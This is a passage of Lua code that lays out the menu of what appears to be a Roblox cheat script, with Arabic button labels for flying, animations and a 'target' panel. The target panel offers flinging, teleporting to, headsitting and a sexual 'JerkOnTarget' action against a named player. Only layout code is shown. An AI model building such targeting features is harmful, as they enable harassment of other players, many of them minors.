    FlySpeedButton.Name = "FlySpeed_Button"
    FlySpeedButton.Parent = CharacterSectionFrame
    FlySpeedButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    FlySpeedButton.BackgroundTransparency = 0.5
    FlySpeedButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    FlySpeedButton.BorderSizePixel = 0
    FlySpeedButton.Position = UDim2.new(0, 25, 0, 125)
    FlySpeedButton.Size = UDim2.new(0, 150, 0, 30)
    FlySpeedButton.Font = Enum.Font.Oswald
    FlySpeedButton.Text = "\239\191\189\216\177\216\185\217\135 \216\167\217\132\216\183\217\138\216\177\216\167\217\134"
    FlySpeedButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    FlySpeedButton.TextScaled = true
    FlySpeedButton.TextSize = 14
    FlySpeedButton.TextWrapped = true
    FlySpeedInput.Name = "FlySpeed_Input"
    FlySpeedInput.Parent = CharacterSectionFrame
    FlySpeedInput.BackgroundColor3 = Color3.fromRGB(SecondaryRed, SecondaryGreen, SecondaryBlue)
    FlySpeedInput.BackgroundTransparency = 0.3
    FlySpeedInput.BorderColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    FlySpeedInput.Position = UDim2.new(0, 210, 0, 125)
    FlySpeedInput.Size = UDim2.new(0, 175, 0, 30)
    FlySpeedInput.Font = Enum.Font.Gotham
    FlySpeedInput.PlaceholderColor3 = Color3.fromRGB(0, 0, 0)
    FlySpeedInput.PlaceholderText = "Number [1-99999]"
    FlySpeedInput.Text = ""
    FlySpeedInput.TextColor3 = Color3.fromRGB(20, 20, 20)
    FlySpeedInput.TextSize = 14
    FlySpeedInput.TextWrapped = true
    ToggleButton.Name = "Fly_Button"
    ToggleButton.Parent = CharacterSectionFrame
    ToggleButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ToggleButton.BackgroundTransparency = 0.5
    ToggleButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ToggleButton.BorderSizePixel = 0
    ToggleButton.Position = UDim2.new(0, 25, 0, 175)
    ToggleButton.Size = UDim2.new(0, 150, 0, 30)
    ToggleButton.Font = Enum.Font.Oswald
    ToggleButton.Text = "\239\191\189\217\131\216\177\216\168\216\170 \216\183\217\138\216\177\216\167\217\134"
    ToggleButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    ToggleButton.TextScaled = true
    ToggleButton.TextSize = 14
    ToggleButton.TextWrapped = true
    TargetSectionFrame.Name = "Target_Section"
    TargetSectionFrame.Parent = BackgroundImageLabel
    TargetSectionFrame.Active = true
    TargetSectionFrame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    TargetSectionFrame.BackgroundTransparency = 1
    TargetSectionFrame.BorderColor3 = Color3.fromRGB(0, 0, 0)
    TargetSectionFrame.BorderSizePixel = 0
    TargetSectionFrame.Position = UDim2.new(0, 105, 0, 30)
    TargetSectionFrame.Size = UDim2.new(0, 395, 0, 320)
    TargetSectionFrame.Visible = false
    TargetSectionFrame.CanvasSize = UDim2.new(0, 0, 1.3, 0)
    TargetSectionFrame.ScrollBarThickness = 5
    TargetImage.Name = "TargetImage"
    TargetImage.Parent = TargetSectionFrame
    TargetImage.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    TargetImage.BorderColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    TargetImage.Position = UDim2.new(0, 25, 0, 25)
    TargetImage.Size = UDim2.new(0, 100, 0, 100)
    TargetImage.Image = "rbxassetid://10818605405"
    TargetNameInput.Name = "TargetName_Input"
    TargetNameInput.Parent = TargetSectionFrame
    TargetNameInput.BackgroundColor3 = Color3.fromRGB(SecondaryRed, SecondaryGreen, SecondaryBlue)
    TargetNameInput.BackgroundTransparency = 0.3
    TargetNameInput.BorderColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    TargetNameInput.Position = UDim2.new(0, 150, 0, 30)
    TargetNameInput.Size = UDim2.new(0, 175, 0, 30)
    TargetNameInput.Font = Enum.Font.Gotham
    TargetNameInput.PlaceholderColor3 = Color3.fromRGB(0, 0, 0)
    TargetNameInput.PlaceholderText = "@target..."
    TargetNameInput.Text = ""
    TargetNameInput.TextColor3 = Color3.fromRGB(20, 20, 20)
    TargetNameInput.TextSize = 14
    TargetNameInput.TextWrapped = true
    ClickTargetToolButton.Name = "ClickTargetTool_Button"
    ClickTargetToolButton.Parent = TargetNameInput
    ClickTargetToolButton.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    ClickTargetToolButton.BackgroundTransparency = 1
    ClickTargetToolButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ClickTargetToolButton.BorderSizePixel = 0
    ClickTargetToolButton.Position = UDim2.new(0, 180, 0, 0)
    ClickTargetToolButton.Size = UDim2.new(0, 30, 0, 30)
    ClickTargetToolButton.Image = "rbxassetid://13769558274"
    UserIDTargetLabel.Name = "UserIDTargetLabel"
    UserIDTargetLabel.Parent = TargetSectionFrame
    UserIDTargetLabel.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    UserIDTargetLabel.BackgroundTransparency = 1
    UserIDTargetLabel.BorderColor3 = Color3.fromRGB(0, 0, 0)
    UserIDTargetLabel.BorderSizePixel = 0
    UserIDTargetLabel.Position = UDim2.new(0, 150, 0, 70)
    UserIDTargetLabel.Size = UDim2.new(0, 300, 0, 75)
    UserIDTargetLabel.Font = Enum.Font.Oswald
    UserIDTargetLabel.Text = "UserID: \nDisplay: \nJoined: "
    UserIDTargetLabel.TextColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    UserIDTargetLabel.TextSize = 18
    UserIDTargetLabel.TextWrapped = true
    UserIDTargetLabel.TextXAlignment = Enum.TextXAlignment.Left
    UserIDTargetLabel.TextYAlignment = Enum.TextYAlignment.Top
    ViewTargetButton.Name = "ViewTarget_Button"
    ViewTargetButton.Parent = TargetSectionFrame
    ViewTargetButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ViewTargetButton.BackgroundTransparency = 0.5
    ViewTargetButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ViewTargetButton.BorderSizePixel = 0
    ViewTargetButton.Position = UDim2.new(0, 25, 0, 200)
    ViewTargetButton.Size = UDim2.new(0, 150, 0, 30)
    ViewTargetButton.Font = Enum.Font.Oswald
    ViewTargetButton.Text = "\239\191\189\216\186\216\170\216\181\216\168\217\131"
    ViewTargetButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    ViewTargetButton.TextScaled = true
    ViewTargetButton.TextSize = 14
    ViewTargetButton.TextWrapped = true
    ViewTargetButton.Name = "ViewTarget_Button"
    ViewTargetButton.Parent = TargetSectionFrame
    ViewTargetButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ViewTargetButton.BackgroundTransparency = 0.5
    ViewTargetButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ViewTargetButton.BorderSizePixel = 0
    ViewTargetButton.Position = UDim2.new(0, 210, 0, 150)
    ViewTargetButton.Size = UDim2.new(0, 150, 0, 30)
    ViewTargetButton.Font = Enum.Font.Oswald
    ViewTargetButton.Text = "\239\191\189\216\180\216\167\217\135\216\175\216\169"
    ViewTargetButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    ViewTargetButton.TextScaled = true
    ViewTargetButton.TextSize = 14
    ViewTargetButton.TextWrapped = true
    FlingTargetButton.Name = "FlingTarget_Button"
    FlingTargetButton.Parent = TargetSectionFrame
    FlingTargetButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    FlingTargetButton.BackgroundTransparency = 0.5
    FlingTargetButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    FlingTargetButton.BorderSizePixel = 0
    FlingTargetButton.Position = UDim2.new(0, 25, 0, 150)
    FlingTargetButton.Size = UDim2.new(0, 150, 0, 30)
    FlingTargetButton.Font = Enum.Font.Oswald
    FlingTargetButton.Text = "\239\191\189\217\132\217\134\217\130"
    FlingTargetButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    FlingTargetButton.TextScaled = true
    FlingTargetButton.TextSize = 14
    FlingTargetButton.TextWrapped = true
    FocusTargetButton.Name = "FocusTarget_Button"
    FocusTargetButton.Parent = TargetSectionFrame
    FocusTargetButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    FocusTargetButton.BackgroundTransparency = 0.5
    FocusTargetButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    FocusTargetButton.BorderSizePixel = 0
    FocusTargetButton.Position = UDim2.new(0, 25, 0, 350)
    FocusTargetButton.Size = UDim2.new(0, 150, 0, 30)
    FocusTargetButton.Font = Enum.Font.Oswald
    FocusTargetButton.Text = "\239\191\189\216\175 \216\170\217\132\217\130\216\167\216\166\217\138"
    FocusTargetButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    FocusTargetButton.TextScaled = true
    FocusTargetButton.TextSize = 14
    FocusTargetButton.TextWrapped = true
    TargetButton.Name = "BenxTarget_Button"
    TargetButton.Parent = TargetSectionFrame
    TargetButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    TargetButton.BackgroundTransparency = 0.5
    TargetButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    TargetButton.BorderSizePixel = 0
    TargetButton.Position = UDim2.new(0, 210, 0, 200)
    TargetButton.Size = UDim2.new(0, 150, 0, 30)
    TargetButton.Font = Enum.Font.Oswald
    TargetButton.Text = "\239\191\189\216\186\216\170\216\181\216\167\216\168"
    TargetButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    TargetButton.TextScaled = true
    TargetButton.TextSize = 14
    TargetButton.TextWrapped = true
    TeleportTargetButton.Name = "TeleportTarget_Button"
    TeleportTargetButton.Parent = TargetSectionFrame
    TeleportTargetButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    TeleportTargetButton.BackgroundTransparency = 0.5
    TeleportTargetButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    TeleportTargetButton.BorderSizePixel = 0
    TeleportTargetButton.Position = UDim2.new(0, 25, 0, 400)
    TeleportTargetButton.Size = UDim2.new(0, 150, 0, 30)
    TeleportTargetButton.Font = Enum.Font.Oswald
    TeleportTargetButton.Text = "\239\191\189\217\134\217\130\217\132"
    TeleportTargetButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    TeleportTargetButton.TextScaled = true
    TeleportTargetButton.TextSize = 14
    TeleportTargetButton.TextWrapped = true
    RepeatTalkButton.Name = "RepeatTalk_Button"
    RepeatTalkButton.Parent = TargetSectionFrame
    RepeatTalkButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    RepeatTalkButton.BackgroundTransparency = 0.5
    RepeatTalkButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    RepeatTalkButton.BorderSizePixel = 0
    RepeatTalkButton.Position = UDim2.new(0, 210, 0, 350)
    RepeatTalkButton.Size = UDim2.new(0, 150, 0, 30)
    RepeatTalkButton.Font = Enum.Font.Oswald
    RepeatTalkButton.Text = "\239\191\189\217\130\217\132\217\138\216\175 \216\167\217\132\217\131\217\132\216\167\217\133"
    RepeatTalkButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    RepeatTalkButton.TextScaled = true
    RepeatTalkButton.TextSize = 14
    RepeatTalkButton.TextWrapped = true
    HeadsitTargetButton.Name = "HeadsitTarget_Button"
    HeadsitTargetButton.Parent = TargetSectionFrame
    HeadsitTargetButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    HeadsitTargetButton.BackgroundTransparency = 0.5
    HeadsitTargetButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    HeadsitTargetButton.BorderSizePixel = 0
    HeadsitTargetButton.Position = UDim2.new(0, 25, 0, 300)
    HeadsitTargetButton.Size = UDim2.new(0, 150, 0, 30)
    HeadsitTargetButton.Font = Enum.Font.Oswald
    HeadsitTargetButton.Text = "\239\191\189\217\132\217\136\216\179 \217\129\217\138 \216\177\216\167\216\179\217\135"
    HeadsitTargetButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    HeadsitTargetButton.TextScaled = true
    HeadsitTargetButton.TextSize = 14
    HeadsitTargetButton.TextWrapped = true
    StandTargetButton.Name = "StandTarget_Button"
    StandTargetButton.Parent = TargetSectionFrame
    StandTargetButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    StandTargetButton.BackgroundTransparency = 0.5
    StandTargetButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    StandTargetButton.BorderSizePixel = 0
    StandTargetButton.Position = UDim2.new(0, 210, 0, 250)
    StandTargetButton.Size = UDim2.new(0, 150, 0, 30)
    StandTargetButton.Font = Enum.Font.Oswald
    StandTargetButton.Text = "\239\191\189\217\133\216\181"
    StandTargetButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    StandTargetButton.TextScaled = true
    StandTargetButton.TextSize = 14
    StandTargetButton.TextWrapped = true
    BackpackTargetButton.Name = "BackpackTarget_Button"
    BackpackTargetButton.Parent = TargetSectionFrame
    BackpackTargetButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    BackpackTargetButton.BackgroundTransparency = 0.5
    BackpackTargetButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    BackpackTargetButton.BorderSizePixel = 0
    BackpackTargetButton.Position = UDim2.new(0, 210, 0, 300)
    BackpackTargetButton.Size = UDim2.new(0, 150, 0, 30)
    BackpackTargetButton.Font = Enum.Font.Oswald
    BackpackTargetButton.Text = "\239\191\189\217\130\217\138\216\168\216\169 \216\184\217\135\216\177"
    BackpackTargetButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    BackpackTargetButton.TextScaled = true
    BackpackTargetButton.TextSize = 14
    BackpackTargetButton.TextWrapped = true
    TargetButton.Name = "JerkOnTarget_Button"
    TargetButton.Parent = TargetSectionFrame
    TargetButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    TargetButton.BackgroundTransparency = 0.5
    TargetButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    TargetButton.BorderSizePixel = 0
    TargetButton.Position = UDim2.new(0, 25, 0, 250)
    TargetButton.Size = UDim2.new(0, 150, 0, 30)
    TargetButton.Font = Enum.Font.Oswald
    TargetButton.Text = "\239\191\189\217\136\217\135\216\167 \216\185\217\132\217\138\217\135"
    TargetButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    TargetButton.TextScaled = true
    TargetButton.TextSize = 14
    TargetButton.TextWrapped = true
    MovingSectionFrame.Name = "Moving_Section"
    MovingSectionFrame.Parent = BackgroundImageLabel
    MovingSectionFrame.Active = true
    MovingSectionFrame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    MovingSectionFrame.BackgroundTransparency = 1
    MovingSectionFrame.BorderColor3 = Color3.fromRGB(0, 0, 0)
    MovingSectionFrame.BorderSizePixel = 0
    MovingSectionFrame.Position = UDim2.new(0, 105, 0, 30)
    MovingSectionFrame.Size = UDim2.new(0, 395, 0, 320)
    MovingSectionFrame.Visible = false
    MovingSectionFrame.CanvasSize = UDim2.new(0, 0, 2, 0)
    MovingSectionFrame.ScrollBarThickness = 5
    DancingSectionFrame.Name = "Dancing_Section"
    DancingSectionFrame.Parent = BackgroundImageLabel
    DancingSectionFrame.Active = true
    DancingSectionFrame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    DancingSectionFrame.BackgroundTransparency = 1
    DancingSectionFrame.BorderColor3 = Color3.fromRGB(0, 0, 0)
    DancingSectionFrame.BorderSizePixel = 0
    DancingSectionFrame.Position = UDim2.new(0, 105, 0, 30)
    DancingSectionFrame.Size = UDim2.new(0, 395, 0, 320)
    DancingSectionFrame.Visible = false
    DancingSectionFrame.CanvasSize = UDim2.new(0, 0, 1.5, 0)
    DancingSectionFrame.ScrollBarThickness = 5
    AnimationsSection.Name = "Animations_Section"
    AnimationsSection.Parent = BackgroundImageLabel
    AnimationsSection.Active = true
    AnimationsSection.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    AnimationsSection.BackgroundTransparency = 1
    AnimationsSection.BorderColor3 = Color3.fromRGB(0, 0, 0)
    AnimationsSection.BorderSizePixel = 0
    AnimationsSection.Position = UDim2.new(0, 105, 0, 30)
    AnimationsSection.Size = UDim2.new(0, 395, 0, 320)
    AnimationsSection.Visible = false
    AnimationsSection.CanvasSize = UDim2.new(0, 0, 0, 0)
    AnimationsSection.ScrollBarThickness = 5
    AlertLabel.Name = "Alert_Label"
    AlertLabel.Parent = AnimationsSection
    AlertLabel.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    AlertLabel.BackgroundTransparency = 1
    AlertLabel.BorderColor3 = Color3.fromRGB(0, 0, 0)
    AlertLabel.BorderSizePixel = 0
    AlertLabel.Position = UDim2.new(0, 43, 0, 12)
    AlertLabel.Size = UDim2.new(0, 300, 0, 100)
    AlertLabel.Font = Enum.Font.SourceSans
    AlertLabel.TextColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    AlertLabel.TextSize = 42
    AlertLabel.Text = "\239\191\189\216\177\216\172\217\137 \216\167\216\174\216\170\217\138\216\167\216\177 \217\134\217\136\216\185 \216\167\217\132\216\167\217\134\217\133\217\138\216\180\217\134 \n>_<"
    AlertLabel.TextWrapped = true
    AlertLabel.TextXAlignment = Enum.TextXAlignment.Center
    AlertLabel.TextYAlignment = Enum.TextYAlignment.Top
    VampireAnimButton.Name = "VampireAnim_Button"
    VampireAnimButton.Parent = MovingSectionFrame
    VampireAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    VampireAnimButton.BackgroundTransparency = 0.5
    VampireAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    VampireAnimButton.BorderSizePixel = 0
    VampireAnimButton.Position = UDim2.new(0, 25, 0, 25)
    VampireAnimButton.Size = UDim2.new(0, 150, 0, 30)
    VampireAnimButton.Font = Enum.Font.Oswald
    VampireAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\217\129\217\133\216\168\216\167\217\138\216\177"
    VampireAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    VampireAnimButton.TextScaled = true
    VampireAnimButton.TextSize = 14
    VampireAnimButton.TextWrapped = true
    DefaultAnimButton.Name = "DefaultAnim_Button"
    DefaultAnimButton.Parent = MovingSectionFrame
    DefaultAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    DefaultAnimButton.BackgroundTransparency = 0.5
    DefaultAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    DefaultAnimButton.BorderSizePixel = 0
    DefaultAnimButton.Position = UDim2.new(0, 210, 0, 25)
    DefaultAnimButton.Size = UDim2.new(0, 150, 0, 30)
    DefaultAnimButton.Font = Enum.Font.Oswald
    DefaultAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\183\216\168\217\138\216\185\217\138\216\169"
    DefaultAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    DefaultAnimButton.TextScaled = true
    DefaultAnimButton.TextSize = 14
    DefaultAnimButton.TextWrapped = true
    HeroAnimButton.Name = "HeroAnim_Button"
    HeroAnimButton.Parent = MovingSectionFrame
    HeroAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    HeroAnimButton.BackgroundTransparency = 0.5
    HeroAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    HeroAnimButton.BorderSizePixel = 0
    HeroAnimButton.Position = UDim2.new(0, 25, 0, 575)
    HeroAnimButton.Size = UDim2.new(0, 150, 0, 30)
    HeroAnimButton.Font = Enum.Font.Oswald
    HeroAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\216\168\216\183\217\132"
    HeroAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    HeroAnimButton.TextScaled = true
    HeroAnimButton.TextSize = 14
    HeroAnimButton.TextWrapped = true
    ZombieClassicAnimButton.Name = "ZombieClassicAnim_Button"
    ZombieClassicAnimButton.Parent = MovingSectionFrame
    ZombieClassicAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ZombieClassicAnimButton.BackgroundTransparency = 0.5
    ZombieClassicAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ZombieClassicAnimButton.BorderSizePixel = 0
    ZombieClassicAnimButton.Position = UDim2.new(0, 25, 0, 75)
    ZombieClassicAnimButton.Size = UDim2.new(0, 150, 0, 30)
    ZombieClassicAnimButton.Font = Enum.Font.Oswald
    ZombieClassicAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\216\178\217\136\217\133\216\168\217\138 \217\131\217\132\216\167\216\179\217\138\217\131"
    ZombieClassicAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    ZombieClassicAnimButton.TextScaled = true
    ZombieClassicAnimButton.TextSize = 14
    ZombieClassicAnimButton.TextWrapped = true
    MageAnimButton.Name = "MageAnim_Button"
    MageAnimButton.Parent = MovingSectionFrame
    MageAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    MageAnimButton.BackgroundTransparency = 0.5
    MageAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    MageAnimButton.BorderSizePixel = 0
    MageAnimButton.Position = UDim2.new(0, 210, 0, 75)
    MageAnimButton.Size = UDim2.new(0, 150, 0, 30)
    MageAnimButton.Font = Enum.Font.Oswald
    MageAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\216\179\216\167\216\173\216\177 "
    MageAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    MageAnimButton.TextScaled = true
    MageAnimButton.TextSize = 14
    MageAnimButton.TextWrapped = true
    GhostAnimButton.Name = "GhostAnim_Button"
    GhostAnimButton.Parent = MovingSectionFrame
    GhostAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    GhostAnimButton.BackgroundTransparency = 0.5
    GhostAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    GhostAnimButton.BorderSizePixel = 0
    GhostAnimButton.Position = UDim2.new(0, 25, 0, 125)
    GhostAnimButton.Size = UDim2.new(0, 150, 0, 30)
    GhostAnimButton.Font = Enum.Font.Oswald
    GhostAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\216\180\216\168\216\173"
    GhostAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    GhostAnimButton.TextScaled = true
    GhostAnimButton.TextSize = 14
    GhostAnimButton.TextWrapped = true
    ElderAnimButton.Name = "ElderAnim_Button"
    ElderAnimButton.Parent = MovingSectionFrame
    ElderAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ElderAnimButton.BackgroundTransparency = 0.5
    ElderAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ElderAnimButton.BorderSizePixel = 0
    ElderAnimButton.Position = UDim2.new(0, 210, 0, 125)
    ElderAnimButton.Size = UDim2.new(0, 150, 0, 30)
    ElderAnimButton.Font = Enum.Font.Oswald
    ElderAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\217\133\216\179\217\134\217\138\217\134 "
    ElderAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    ElderAnimButton.TextScaled = true
    ElderAnimButton.TextSize = 14
    ElderAnimButton.TextWrapped = true
    LevitationAnimButton.Name = "LevitationAnim_Button"
    LevitationAnimButton.Parent = MovingSectionFrame
    LevitationAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    LevitationAnimButton.BackgroundTransparency = 0.5
    LevitationAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    LevitationAnimButton.BorderSizePixel = 0
    LevitationAnimButton.Position = UDim2.new(0, 25, 0, 175)
    LevitationAnimButton.Size = UDim2.new(0, 150, 0, 30)
    LevitationAnimButton.Font = Enum.Font.Oswald
    LevitationAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\216\170\217\131\216\168\216\177 "
    LevitationAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    LevitationAnimButton.TextScaled = true
    LevitationAnimButton.TextSize = 14
    LevitationAnimButton.TextWrapped = true
    AstronautAnimButton.Name = "AstronautAnim_Button"
    AstronautAnimButton.Parent = MovingSectionFrame
    AstronautAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    AstronautAnimButton.BackgroundTransparency = 0.5
    AstronautAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    AstronautAnimButton.BorderSizePixel = 0
    AstronautAnimButton.Position = UDim2.new(0, 210, 0, 175)
    AstronautAnimButton.Size = UDim2.new(0, 150, 0, 30)
    AstronautAnimButton.Font = Enum.Font.Oswald
    AstronautAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\177\216\167\216\166\216\175 \216\167\217\132\217\129\216\182\216\167\216\161"
    AstronautAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    AstronautAnimButton.TextScaled = true
    AstronautAnimButton.TextSize = 14
    AstronautAnimButton.TextWrapped = true
    NinjaAnimButton.Name = "NinjaAnim_Button"
    NinjaAnimButton.Parent = MovingSectionFrame
    NinjaAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    NinjaAnimButton.BackgroundTransparency = 0.5
    NinjaAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    NinjaAnimButton.BorderSizePixel = 0
    NinjaAnimButton.Position = UDim2.new(0, 25, 0, 225)
    NinjaAnimButton.Size = UDim2.new(0, 150, 0, 30)
    NinjaAnimButton.Font = Enum.Font.Oswald
    NinjaAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\217\134\217\138\217\134\216\172\216\167"
    NinjaAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    NinjaAnimButton.TextScaled = true
    NinjaAnimButton.TextSize = 14
    NinjaAnimButton.TextWrapped = true
    WerewolfAnimButton.Name = "WerewolfAnim_Button"
    WerewolfAnimButton.Parent = MovingSectionFrame
    WerewolfAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    WerewolfAnimButton.BackgroundTransparency = 0.5
    WerewolfAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    WerewolfAnimButton.BorderSizePixel = 0
    WerewolfAnimButton.Position = UDim2.new(0, 210, 0, 225)
    WerewolfAnimButton.Size = UDim2.new(0, 150, 0, 30)
    WerewolfAnimButton.Font = Enum.Font.Oswald
    WerewolfAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\216\176\216\166\216\168 "
    WerewolfAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    WerewolfAnimButton.TextScaled = true
    WerewolfAnimButton.TextSize = 14
    WerewolfAnimButton.TextWrapped = true
    CartoonAnimButton.Name = "CartoonAnim_Button"
    CartoonAnimButton.Parent = MovingSectionFrame
    CartoonAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    CartoonAnimButton.BackgroundTransparency = 0.5
    CartoonAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    CartoonAnimButton.BorderSizePixel = 0
    CartoonAnimButton.Position = UDim2.new(0, 25, 0, 275)
    CartoonAnimButton.Size = UDim2.new(0, 150, 0, 30)
    CartoonAnimButton.Font = Enum.Font.Oswald
    CartoonAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\217\131\216\167\216\177\216\170\217\136\217\134 "
    CartoonAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    CartoonAnimButton.TextScaled = true
    CartoonAnimButton.TextSize = 14
    CartoonAnimButton.TextWrapped = true
    PirateAnimButton.Name = "PirateAnim_Button"
    PirateAnimButton.Parent = MovingSectionFrame
    PirateAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    PirateAnimButton.BackgroundTransparency = 0.5
    PirateAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    PirateAnimButton.BorderSizePixel = 0
    PirateAnimButton.Position = UDim2.new(0, 210, 0, 275)
    PirateAnimButton.Size = UDim2.new(0, 150, 0, 30)
    PirateAnimButton.Font = Enum.Font.Oswald
    PirateAnimButton.Text = "\239\191\189\216\180\217\138\216\169 \216\167\217\132\217\130\216\177\216\181\216\167\217\134"
    PirateAnimButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    PirateAnimButton.TextScaled = true
    PirateAnimButton.TextSize = 14
    PirateAnimButton.TextWrapped = true
    SneakyAnimButton.Name = "SneakyAnim_Button"
    SneakyAnimButton.Parent = MovingSectionFrame
    SneakyAnimButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    SneakyAnimButton.BackgroundTransparency = 0.5
    SneakyAnimButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    SneakyAnimButton.BorderSizePixel = 0
    SneakyAnimButton.Position = UDim2.new(0, 25, 0, 325)
    SneakyAnimButton.Size = UDim2.new(0, 150, 0, 30)
    SneakyAnimButton.Font = Enum.Font.Oswald
